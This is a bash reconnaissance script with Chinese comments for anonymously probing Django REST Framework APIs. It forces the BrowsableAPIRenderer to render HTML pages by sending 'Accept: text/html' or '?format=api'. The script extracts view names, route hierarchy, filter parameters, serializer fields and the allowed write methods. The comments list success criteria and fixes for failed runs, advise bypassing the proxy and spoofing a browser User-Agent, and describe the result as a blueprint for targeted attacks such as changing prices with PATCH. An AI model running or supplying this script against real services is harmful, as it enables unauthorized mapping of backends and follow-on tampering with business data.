#!/usr/bin/env bash
# =============================================================================
# DRF BrowsableAPIRenderer 匿名开放：Accept: text/html 即渲染自描述页，
# 泄露视图名、内部路由层级、filterset 全参数、序列化器字段结构、写方法清单
# =============================================================================
# 前置：零凭据（匿名）。很多实例需直连（--noproxy '*'），走本机 mitm 代理会全部超时/TLS EOF。
# 关键技巧：把 URL 后缀 ?format=api 或加头 Accept: text/html —— 不加时 DRF 默认回 JSON 401/403，
#          加了才走 BrowsableAPIRenderer 渲染出 HTML 自描述页。
#
# 判据
#   a) HTTP 200（或 401/403，DRF 仍渲染页面）且 content-type: text/html，
#      <title>... – Django REST framework</title>
#   b) 页面含 Filter 段（filterset 全参数清单）与面包屑（如 Api Root > Order List），泄露内部路由层级
#   c) 详情页含 "Allow: GET, PUT, PATCH, DELETE, HEAD, OPTIONS"，暴露写方法声明
#   d) 详情页含序列化器字段清单（含嵌套结构，如 customer data / items / customer notes）
#   e) 401 时响应体依然是 ~5-9KB 的 DRF 页面（不是 179B 的应用 404），这就是泄露
#
# 常见失败原因
#   * 返回 application/json 的 401/403 -> 没带 Accept: text/html（或没加 ?format=api），被内容协商成 JSON
#   * 全部超时 / TLS EOF            -> 走代理了，改 --noproxy '*'
#   * 179B 的 <title>Not Found</title> -> 应用 404（Django 自带），说明该路径不存在，不是 DRF 页面
#   * /api/schema/ 404              -> 未装 drf-spectacular/drf-yasg；本攻击面来自 BrowsableAPIRenderer 而非 schema 端点
#
# 价值：匿名拿到后端 API 的视图名/方法允许集（含写方法）/过滤参数/序列化器字段，为定向验证
#      （如 PATCH 改价、按订单序列化器字段构造请求体）提供精确蓝图。本身通常不直接出业务数据。
# =============================================================================
set -u
BASE="${BASE:-https://<host>}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
CURL="curl -sk --noproxy '*' -m 20 -A $UA"

echo "== [0] 指纹：确认是 DRF 且 BrowsableAPIRenderer 开着 =="
$CURL -H 'Accept: text/html' "$BASE/api/" | grep -oiE '<title>[^<]*</title>|Django REST framework' | head -3

echo "== [1] 列表视图：filterset 全参数 =="
$CURL -H 'Accept: text/html' -o /tmp/drf_list.html -w 'HTTP %{http_code} size=%{size_download}\n' "$BASE/api/<resource>/"
grep -oiE '<title>[^<]*</title>' /tmp/drf_list.html
python3 - <<'PY'
import re
s=open('/tmp/drf_list.html',encoding='utf-8',errors='ignore').read()
m=re.search(r'id="filters"[\s\S]{0,3000}',s)
print(re.findall(r'<option value="([^"]+)"', m.group(0)) if m else 'no filter block')
PY

echo "== [2] 详情视图：序列化器字段 + Allow 写方法（把 <uuid> 换成真实/任取一个 id） =="
$CURL -H 'Accept: text/html' -D /tmp/drf_det.hdr -o /tmp/drf_det.html -w 'HTTP %{http_code} size=%{size_download}\n' "$BASE/api/<resource>/<id>/?format=api"
grep -iE '^allow:' /tmp/drf_det.hdr
python3 - <<'PY'
import re,html
s=open('/tmp/drf_det.html',encoding='utf-8',errors='ignore').read()
print(html.unescape(' '.join(re.findall(r'<label[^>]*for="id_([^"]+)"', s))) or '[no form fields]')
PY

echo "== [3] 401 也照渲染：业务域路由同样泄露视图名与序列化器结构 =="
$CURL -H 'Accept: text/html' -o /tmp/drf_orders.html -w 'HTTP %{http_code} size=%{size_download}\n' "$BASE/api/<orders-app>/<orders-resource>/"
grep -oiE '<title>[^<]*</title>|Api Root' /tmp/drf_orders.html | head -5

echo "== [4] 阴性对照：schema 端点（drf-spectacular/drf-yasg）是否存在 =="
$CURL -o /dev/null -w 'schema HTTP %{http_code}\n' "$BASE/api/schema/"